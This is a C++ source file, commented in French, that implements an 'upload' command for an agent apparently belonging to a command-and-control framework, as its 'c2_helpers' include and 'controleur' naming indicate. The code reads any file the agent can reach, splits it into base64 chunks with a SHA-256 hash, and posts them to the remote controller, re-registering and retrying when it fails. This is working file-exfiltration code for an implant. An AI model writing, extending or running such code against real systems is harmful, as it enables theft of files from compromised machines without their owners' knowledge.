#define _CRT_SECURE_NO_WARNINGS

#include "commands_internal.h"
#include "base64.h"
#include "c2_helpers.h"
#include "config.h"
#include "error.h"
#include "json.h"
#include "log.h"
#include "network.h"
#include "sha256.h"
#include <cstdio>
#include <cstdlib>
#include <random>
#include <string>
#include <windows.h>

namespace {

// --- generation d'un upload_id --------------------------------------------
// 32 hex chars, aleatoire. Pas besoin d'unicite cryptographique : juste
// d'unicite par session. std::mt19937 suffit et evite une dependance OLE.
std::string generate_upload_id() {
    static std::mt19937 rng(std::random_device{}());
    static const char hex[] = "0123456789abcdef";
    std::uniform_int_distribution<int> pick(0, 15);
    std::string id;
    id.reserve(32);
    for (int i = 0; i < 32; ++i) {
        id += hex[pick(rng)];
    }
    return id;
}

// --- parsing des arguments -------------------------------------------------
// upload <chemin> [--chunk-size <octets>]
struct UploadArgs {
    std::string path;
    std::size_t chunk_size = MaxUploadChunkBytes;
    bool valid = false;
};

UploadArgs parse_args(const std::string& raw) {
    UploadArgs args;
    const std::string line = cmd::trim(raw);
    if (line.empty()) {
        return args;
    }

    // On decoupe en respectant les guillemets : upload "C:\a b\file"
    std::string path;
    std::size_t i = 0;
    if (line[0] == '"') {
        const std::size_t close = line.find('"', 1);
        if (close == std::string::npos) {
            return args;
        }
        path = line.substr(1, close - 1);
        i = close + 1;
    } else {
        const std::size_t space = line.find_first_of(" \t");
        if (space == std::string::npos) {
            path = line;
            i = line.size();
        } else {
            path = line.substr(0, space);
            i = space;
        }
    }

    // Option --chunk-size <n>
    std::size_t chunk_size = MaxUploadChunkBytes;
    while (i < line.size()) {
        // Skip whitespace
        while (i < line.size() && (line[i] == ' ' || line[i] == '\t')) ++i;
        if (i >= line.size()) break;

        const std::size_t start = i;
        while (i < line.size() && line[i] != ' ' && line[i] != '\t') ++i;
        const std::string token = line.substr(start, i - start);

        if (token == "--chunk-size") {
            while (i < line.size() && (line[i] == ' ' || line[i] == '\t')) ++i;
            const std::size_t num_start = i;
            while (i < line.size() && line[i] >= '0' && line[i] <= '9') ++i;
            if (num_start == i) {
                return args;   // --chunk-size sans valeur
            }
            const std::string num = line.substr(num_start, i - num_start);
            const unsigned long long parsed = std::strtoull(num.c_str(), nullptr, 10);
            if (parsed == 0 || parsed > MaxUploadChunkBytes) {
                return args;   // valeur invalide
            }
            chunk_size = static_cast<std::size_t>(parsed);
        } else {
            return args;   // option inconnue
        }
    }

    args.path = path;
    args.chunk_size = chunk_size;
    args.valid = true;
    return args;
}

// --- un chunk a envoyer ----------------------------------------------------
struct Chunk {
    std::size_t index;
    std::size_t total;
    std::string data_base64;
};

// Envoie un chunk au controleur. Gere le 401 (re-enregistrement) et les
// erreurs reseau/5xx (backoff). Retourne true si le chunk a ete accepte.
bool send_chunk(Session& session,
                const std::string& upload_id,
                const std::string& file_name,
                const Chunk& chunk,
                const std::string& sha256_hex,
                int& failures) {
    JsonObject body;
    body.add("upload_id", upload_id)
        .add_int("chunk_index", static_cast<long long>(chunk.index))
        .add_int("chunk_total", static_cast<long long>(chunk.total))
        .add("file_name", file_name)
        .add("data", chunk.data_base64);

    // Le sha256 n'est connu qu'a la fin : on l'ajoute uniquement sur le
    // dernier chunk.
    if (chunk.index + 1 == chunk.total) {
        body.add("sha256", sha256_hex);
    }

    const std::string payload = body.dump();

    for (;;) {
        if (stop_requested()) {
            return false;
        }

        const HttpReply reply = post_json(UploadPath, payload, session.session_token);

        if (reply.result == SendResult::NetworkError) {
            if (!wait_backoff(reply, failures)) return false;
            continue;
        }

        if (reply.status == 401) {
            // Session expiree : on se re-enregistre et on renvoie le meme chunk.
            session.session_token.clear();
            if (!register_session(session.session_token)) {
                if (!wait_backoff(reply, failures)) return false;
                continue;
            }
            failures = 0;
            continue;
        }

        if (reply.status == 200) {
            failures = 0;
            return true;
        }

        // 4xx autre que 401 : le chunk est refuse, inutile de retenter.
        if (reply.status >= 400 && reply.status < 500) {
            log_line("chunk " + std::to_string(chunk.index) +
                     " refuse (HTTP " + std::to_string(reply.status) + ") : " +
                     reply.body);
            return false;
        }

        // 5xx : on retente.
        if (!wait_backoff(reply, failures)) return false;
    }
}

}  // namespace

namespace cmd {

std::string upload(Session& session, const std::string& args_raw) {
    const UploadArgs args = parse_args(args_raw);
    if (!args.valid || args.path.empty()) {
        return "Usage : upload <chemin> [--chunk-size <octets>]";
    }

    // 1. Resolution du chemin (relatif a session.cwd).
    const std::string resolved = resolve_path(session, args.path);

    // 2. Ouverture du fichier.
    FILE* file = fopen(resolved.c_str(), "rb");
    if (!file) {
        return format_errno("impossible d'ouvrir " + resolved);
    }

    // 3. Taille du fichier (_fseeki64/_ftelli64 pour supporter > 2 Go).
    if (_fseeki64(file, 0, SEEK_END) != 0) {
        fclose(file);
        return format_errno("_fseeki64(" + resolved + ")");
    }
    const long long file_size = _ftelli64(file);
    if (file_size < 0) {
        fclose(file);
        return format_errno("_ftelli64(" + resolved + ")");
    }
    rewind(file);

    // 4. Calcul de chunk_total. Fichier vide -> 1 chunk de 0 octet.
    const std::size_t chunk_size = args.chunk_size;
    const std::size_t chunk_total =
        (file_size == 0) ? 1
                         : (static_cast<std::size_t>(file_size) + chunk_size - 1) / chunk_size;

    // 5. Nom de base du fichier (ce qui suit le dernier separateur).
    const std::size_t slash = resolved.find_last_of("\\/");
    const std::string file_name =
        (slash == std::string::npos) ? resolved : resolved.substr(slash + 1);

    // 6. upload_id.
    const std::string upload_id = generate_upload_id();

    log_line("upload " + resolved + " : " + std::to_string(file_size) +
             " octets, " + std::to_string(chunk_total) + " chunk(s), id=" + upload_id);

    // 7. Lecture + hash + envoi, chunk par chunk.
    Sha256 hasher;
    std::string sha256_hex;
    int failures = 0;
    std::size_t chunk_index = 0;

    std::string buffer;
    buffer.reserve(chunk_size);

    while (chunk_index < chunk_total) {
        if (stop_requested()) {
            fclose(file);
            return "upload interrompu au chunk " + std::to_string(chunk_index) +
                   "/" + std::to_string(chunk_total);
        }

        // Remplir `buffer` avec au plus `chunk_size` octets.
        buffer.clear();
        std::size_t remaining = chunk_size;
        while (remaining > 0) {
            char tmp[UploadReadBufferBytes];
            const std::size_t to_read = (remaining < sizeof(tmp)) ? remaining : sizeof(tmp);
            const std::size_t read = fread(tmp, 1, to_read, file);
            if (read == 0) {
                break;
            }
            buffer.append(tmp, read);
            remaining -= read;
        }

        // Hash en streaming : on ajoute au fur et a mesure.
        if (!hasher.update(buffer.data(), buffer.size())) {
            fclose(file);
            return "echec du calcul sha256";
        }

        // Si c'est le dernier chunk, on finalise le hash MAINTENANT pour
        // pouvoir l'inclure dans l'envoi.
        if (chunk_index + 1 == chunk_total) {
            if (!hasher.finish(sha256_hex)) {
                fclose(file);
                return "echec de la finalisation sha256";
            }
        }

        Chunk chunk;
        chunk.index = chunk_index;
        chunk.total = chunk_total;
        chunk.data_base64 = base64_encode(buffer);

        if (!send_chunk(session, upload_id, file_name, chunk, sha256_hex, failures)) {
            fclose(file);
            return "upload interrompu au chunk " + std::to_string(chunk_index) +
                   "/" + std::to_string(chunk_total);
        }

        ++chunk_index;
    }

    fclose(file);

    return "upload de " + file_name + " termine : " +
           std::to_string(chunk_total) + " chunk(s), sha256=" + sha256_hex;
}

}  // namespace cmd